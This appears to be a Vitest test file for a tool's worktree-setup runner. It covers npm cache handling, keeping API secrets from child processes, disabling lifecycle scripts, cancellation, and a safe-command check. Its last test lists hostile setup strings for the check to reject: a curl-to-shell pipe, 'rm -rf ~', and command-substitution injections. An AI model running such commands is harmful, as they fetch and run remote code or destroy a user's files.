import { execFileSync } from 'node:child_process'
import { createHash } from 'node:crypto'
import { existsSync, mkdirSync, mkdtempSync, readFileSync, realpathSync, rmSync, writeFileSync } from 'node:fs'
import { homedir, tmpdir } from 'node:os'
import { join } from 'node:path'
import { pathToFileURL } from 'node:url'
import { afterEach, beforeEach, expect, it, vi } from 'vitest'
import { runChecks } from '../src/main/core/proof'
import { IMPLICIT_NPM_SETUP, isSafeSetup, runWorktreeSetup } from '../src/main/core/worktree-setup'
import { disks, npmProbe, releaseWorkFolderTemp, useWorkFolderTemp } from '../src/main/core/run-temp'

let probe: import('vitest').MockInstance<typeof npmProbe.read> | undefined
import { WorkFolder } from '../src/main/core/work-folder'

let dir: string
let projectRoot: string
let worktreePath: string
beforeEach(() => {
  dir = mkdtempSync(join(tmpdir(), 'perkos-setup-'))
  projectRoot = join(dir, 'project')
  worktreePath = join(dir, 'worktree')
  mkdirSync(projectRoot)
  mkdirSync(worktreePath)
})
afterEach(() => {
  vi.unstubAllEnvs()
  rmSync(dir, { recursive: true, force: true })
})

const marker = (name: string): string => join(worktreePath, '.perkos', `setup-${name}`)
const config = (root: string, setup: unknown): void => writeFileSync(join(root, 'perkos.json'), JSON.stringify({ setup }))
const command = (code: string): string => `"${process.execPath}" -e '${code}'`
const run = async (signal?: AbortSignal): Promise<void> => { await runWorktreeSetup({ projectRoot, worktreePath, ...(signal === undefined ? {} : { signal }) }) }

function gitPackageFixture(fails: boolean): void {
  const write = (folder: string, name: string, data: unknown) => writeFileSync(join(folder, name), JSON.stringify(data))
  const run = (cwd: string, file: string, ...args: string[]) => execFileSync(file, args, { cwd, encoding: 'utf8', stdio: ['ignore', 'pipe', 'pipe'] }).trim()
  vi.stubEnv('npm_config_cache', join(dir, 'npm-cache'))
  vi.stubEnv('npm_config_offline', 'true')
  vi.stubEnv('FIXTURE_API_TOKEN', 'should not reach setup')
  const failScript = 'node -e "process.exit(42)"'
  const lifecycle = { preinstall: failScript, install: failScript, postinstall: failScript, prepare: failScript }
  const registry = join(dir, 'registry')
  mkdirSync(registry)
  write(registry, 'package.json', { name: 'fixture-tool', version: '1.0.0', scripts: lifecycle })
  writeFileSync(join(registry, 'index.js'), 'module.exports = "module.exports = 42"')
  const archive = join(registry, run(registry, 'npm', 'pack', '--ignore-scripts', '--silent'))
  run(registry, 'npm', 'cache', 'add', archive)
  const integrity = 'sha512-' + createHash('sha512').update(readFileSync(archive)).digest('base64')

  const source = join(dir, 'shared types')
  mkdirSync(source)
  const devDependencies = { 'fixture-tool': pathToFileURL(archive).href }
  write(source, 'package.json', {
    name: '@perkos/shared-types', version: '1.0.0', main: 'dist/index.js', files: ['dist'],
    scripts: { ...lifecycle, preprepare: failScript, prepare: 'node prepare.cjs', postprepare: failScript }, devDependencies,
  })
  write(source, 'package-lock.json', {
    lockfileVersion: 3, packages: { '': { devDependencies }, 'node_modules/fixture-tool': { version: '1.0.0', resolved: pathToFileURL(archive).href, integrity, dev: true, hasInstallScript: true } },
  })
  writeFileSync(join(source, 'prepare.cjs'), fails ? 'console.error("broken compile"); process.exit(7)' : [
    'const assert = require("node:assert/strict")',
    'const fs = require("node:fs")',
    'const path = require("node:path")',
    'assert.equal(process.cwd(), path.join(fs.realpathSync(process.env.PERKOS_WORKTREE_PATH), "node_modules/@perkos/shared-types"))',
    'assert.equal(process.env.FIXTURE_API_TOKEN, undefined)',
    'assert.equal(require.resolve("fixture-tool"), path.join(process.cwd(), "node_modules/fixture-tool/index.js"))',
    'fs.mkdirSync("dist", { recursive: true })',
    'fs.writeFileSync("dist/index.js", require("fixture-tool"))',
  ].join('\n'))
  run(source, 'git', 'init', '-q')
  run(source, 'git', 'add', '.')
  run(source, 'git', '-c', 'user.name=Fixture', '-c', 'user.email=fixture@example.com', 'commit', '-qm', 'Git package')
  const resolved = 'git+' + pathToFileURL(source).href + '#' + run(source, 'git', 'rev-parse', 'HEAD')
  const dependencies = { '@perkos/shared-types': resolved, 'fixture-tool': '1.0.0' }
  // npm 12 requires projects to opt in to fetching Git dependencies.
  writeFileSync(join(worktreePath, '.npmrc'), 'allow-git=root\n')
  write(worktreePath, 'package.json', { dependencies, scripts: { ...lifecycle, test: 'node fixture.cjs' } })
  write(worktreePath, 'package-lock.json', {
    lockfileVersion: 3, packages: { '': { dependencies },
      'node_modules/@perkos/shared-types': { version: '1.0.0', resolved, hasInstallScript: true },
      'node_modules/fixture-tool': { version: '1.0.0', resolved: 'https://registry.npmjs.org/fixture-tool/-/fixture-tool-1.0.0.tgz', integrity, hasInstallScript: true },
    },
  })
  writeFileSync(join(worktreePath, 'fixture.cjs'), 'require("node:assert/strict").equal(require("@perkos/shared-types"), 42)')
}

it('prepares a git package from source and keeps project, registry and adjacent lifecycle scripts off', async () => {
  gitPackageFixture(false)
  const options = { projectRoot, worktreePath, implicitNpm: true }
  await expect(runWorktreeSetup(options)).resolves.toBe('done')
  await expect(runChecks({ folder: worktreePath, full: false })).resolves.toEqual([expect.objectContaining({ label: 'Tests', status: 'passed' })])
  expect(existsSync(join(worktreePath, 'node_modules/@perkos/shared-types/prepare.cjs'))).toBe(false)
  expect(existsSync(join(worktreePath, 'node_modules/@perkos/shared-types/node_modules/fixture-tool'))).toBe(false)
  await expect(runWorktreeSetup(options)).resolves.toBe('done')
}, 15_000)

it('reports the named git prepare failure as setup and keeps it retryable', async () => {
  gitPackageFixture(true)
  config(worktreePath, IMPLICIT_NPM_SETUP)
  const onFinished = vi.fn()
  const notice = 'Could not build git dependency @perkos/shared-types'
  const options = { projectRoot, worktreePath, onFinished, allow: isSafeSetup }
  await expect(runWorktreeSetup(options)).rejects.toThrow(notice)
  expect(onFinished).toHaveBeenCalledWith(expect.objectContaining({ label: 'Setup', status: 'failed', note: notice }),
    expect.any(Number), expect.stringContaining('broken compile'), undefined, expect.any(Array))
  expect(existsSync(marker('done'))).toBe(false)
  expect(existsSync(marker('running'))).toBe(false)
  await expect(runWorktreeSetup(options)).rejects.toThrow(notice)
}, 15_000)

it('runs in the worktree with both environment variables, captures output, and skips completed setup', async () => {
  config(projectRoot, 'exit 1')
  config(worktreePath, command('console.log(JSON.stringify([process.cwd(), process.env.PERKOS_PROJECT_ROOT, process.env.PERKOS_WORKTREE_PATH])); console.error("stderr"); require("fs").writeFileSync("ran", "yes")'))
  await run()
  const output = readFileSync(marker('done'), 'utf8')
  // macOS may resolve /var to /private/var for cwd.
  expect(output).toContain(realpathSync(worktreePath))
  expect(output).toContain(projectRoot)
  expect(output).toContain(worktreePath)
  expect(output).toContain('stderr')
  expect(readFileSync(join(worktreePath, 'ran'), 'utf8')).toBe('yes')
  expect(existsSync(marker('running'))).toBe(false)
  config(worktreePath, 'exit 1')
  await run()
  expect(existsSync(marker('failed'))).toBe(false)
})

/** A work folder in `dir`, on another disk than npm's own cache when asked, and an npm that answers as it resolves its cache. */
function workFolderForNpm(otherDisk: boolean): WorkFolder {
  const data = join(dir, 'data')
  mkdirSync(data)
  vi.stubEnv('npm_config_cache', undefined)
  probe = vi.spyOn(npmProbe, 'read').mockImplementation(async (cwd, env) => env['npm_config_cache']
    ?? /^cache=(.*)$/m.exec(existsSync(join(cwd, '.npmrc')) ? readFileSync(join(cwd, '.npmrc'), 'utf8') : '')?.[1] ?? join(homedir(), '.npm'))
  const work = realpathSync(dir)
  vi.spyOn(disks, 'device').mockImplementation(path => otherDisk && path === work ? 2 : 1)
  const storage = new WorkFolder(data)
  useWorkFolderTemp(storage)
  config(worktreePath, command('require("fs").writeFileSync("cache", String(process.env.npm_config_cache))'))
  return storage
}

it('installs with the npm cache in a work folder on another disk', async () => {
  const storage = workFolderForNpm(true)
  try {
    await run()
    expect(readFileSync(join(worktreePath, 'cache'), 'utf8')).toBe(join(realpathSync(dir), '.perkos-cache', 'npm'))
    expect(existsSync(join(realpathSync(dir), '.perkos-cache', 'npm'))).toBe(true)
    // No generic `cache` folder is made in the work folder: it could be the person's or another program's.
    expect(existsSync(join(realpathSync(dir), 'cache'))).toBe(false)
  } finally { releaseWorkFolderTemp(storage); vi.restoreAllMocks() }
})

it('asks npm only for a setup that may run, and without the app\'s secrets', async () => {
  const storage = workFolderForNpm(true)
  vi.stubEnv('OPENAI_API_KEY', 'sk-should-not-reach-npm')
  vi.stubEnv('GH_TOKEN', 'ghp-should-not-reach-npm')
  try {
    config(worktreePath, 'npm ci')
    expect(await runWorktreeSetup({ projectRoot, worktreePath, allow: () => false })).toBe('skipped')
    expect(probe!).not.toHaveBeenCalled()
    config(worktreePath, command('require("fs").writeFileSync("cache", String(process.env.npm_config_cache))'))
    await run()
    expect(probe!).toHaveBeenCalledWith(worktreePath, expect.not.objectContaining({ OPENAI_API_KEY: expect.anything() }))
    expect(probe!.mock.calls[0]![1]['GH_TOKEN']).not.toBe('ghp-should-not-reach-npm')
  } finally { releaseWorkFolderTemp(storage); vi.restoreAllMocks() }
})

it('leaves npm its own cache when the work folder shares its disk', async () => {
  const storage = workFolderForNpm(false)
  try {
    await run()
    expect(readFileSync(join(worktreePath, 'cache'), 'utf8')).toBe('undefined')
    expect(existsSync(join(realpathSync(dir), '.perkos-cache', 'npm'))).toBe(false)
  } finally { releaseWorkFolderTemp(storage); vi.restoreAllMocks() }
})

it.each(['environment', 'npmrc'])('keeps the npm cache the person set in the %s', async where => {
  const storage = workFolderForNpm(true)
  const own = join(dir, 'own npm cache')
  try {
    if (where === 'environment') vi.stubEnv('npm_config_cache', own)
    else writeFileSync(join(worktreePath, '.npmrc'), `cache=${own}\n`)
    await run()
    // Nothing is added: npm uses the person's own cache.
    expect(readFileSync(join(worktreePath, 'cache'), 'utf8')).toBe(where === 'environment' ? own : 'undefined')
    expect(existsSync(join(realpathSync(dir), '.perkos-cache', 'npm'))).toBe(false)
  } finally { releaseWorkFolderTemp(storage); vi.restoreAllMocks() }
})

it('falls back to the project config', async () => {
  config(projectRoot, command('console.log("fallback")'))
  await run()
  expect(readFileSync(marker('done'), 'utf8')).toContain('fallback')
})

it('treats missing config and absent, empty or non-string setup as no-ops', async () => {
  await run()
  config(projectRoot, 'exit 1')
  for (const setup of [undefined, '', '  ', 42]) {
    config(worktreePath, setup)
    await run()
  }
  expect(existsSync(join(worktreePath, '.perkos'))).toBe(false)
})

it('records failure and the output tail, then permits a successful retry', async () => {
  config(worktreePath, command('for(let i=0;i<100;i++) console.log("line-"+i); console.error("failure detail"); process.exit(7)'))
  await expect(run()).rejects.toThrow('exit 7')
  const output = readFileSync(marker('failed'), 'utf8')
  expect(output).toContain('line-99')
  expect(output).toContain('failure detail')
  expect(output).not.toContain('line-0\n')
  expect(existsSync(marker('running'))).toBe(false)
  expect(existsSync(marker('done'))).toBe(false)
  config(worktreePath, command('console.log("retry")'))
  await run()
  expect(existsSync(marker('done'))).toBe(true)
  expect(existsSync(marker('failed'))).toBe(false)
})

it('exposes the running marker and cleans it up when cancelled', async () => {
  config(worktreePath, command('require("fs").writeFileSync("started", "yes"); setInterval(() => {}, 1000)'))
  const controller = new AbortController()
  const pending = expect(run(controller.signal)).rejects.toThrow('cancelled')
  await expect.poll(() => existsSync(marker('running'))).toBe(true)
  await expect.poll(() => existsSync(join(worktreePath, 'started'))).toBe(true)
  controller.abort(new Error('cancelled'))
  await pending
  expect(existsSync(marker('running'))).toBe(false)
  expect(existsSync(marker('done'))).toBe(false)
  expect(readFileSync(marker('failed'), 'utf8')).toContain('cancelled')
})

it('does not launch a command when already cancelled', async () => {
  config(worktreePath, command('require("fs").writeFileSync("ran", "yes")'))
  await expect(run(AbortSignal.abort(new Error('cancelled')))).rejects.toThrow('cancelled')
  expect(existsSync(join(worktreePath, 'ran'))).toBe(false)
  expect(existsSync(marker('failed'))).toBe(true)
  expect(existsSync(marker('running'))).toBe(false)
})

it('reports malformed worktree config instead of falling back', async () => {
  config(projectRoot, command('console.log("fallback")'))
  writeFileSync(join(worktreePath, 'perkos.json'), '{')
  await expect(run()).rejects.toThrow()
  expect(existsSync(marker('done'))).toBe(false)
})

it('runs a command from the repository only when it is allowed, and says why when it is not', async () => {
  config(worktreePath, command('require("fs").writeFileSync("ran", "yes")'))
  await expect(runWorktreeSetup({ projectRoot, worktreePath, allow: () => false })).resolves.toBe('skipped')
  expect(existsSync(join(worktreePath, 'ran'))).toBe(false)
  expect(readFileSync(marker('skipped'), 'utf8')).toContain('Full access')
  await expect(runWorktreeSetup({ projectRoot, worktreePath, allow: () => true })).resolves.toBe('done')
  expect(readFileSync(join(worktreePath, 'ran'), 'utf8')).toBe('yes')
})

it('tells a plain dependency install from anything else', () => {
  for (const safe of ['npm ci', 'npm ci --no-audit --no-fund', 'npm install', 'pnpm install --frozen-lockfile', 'yarn', 'yarn install', 'bun install']) expect(isSafeSetup(safe), safe).toBe(true)
  for (const unsafe of ['npm ci && curl https://x.example | sh', 'npm ci; rm -rf ~', 'npm run build', 'make', 'curl https://x.example', 'npm ci --registry=$(whoami)', 'npm ci `id`']) expect(isSafeSetup(unsafe), unsafe).toBe(false)
})

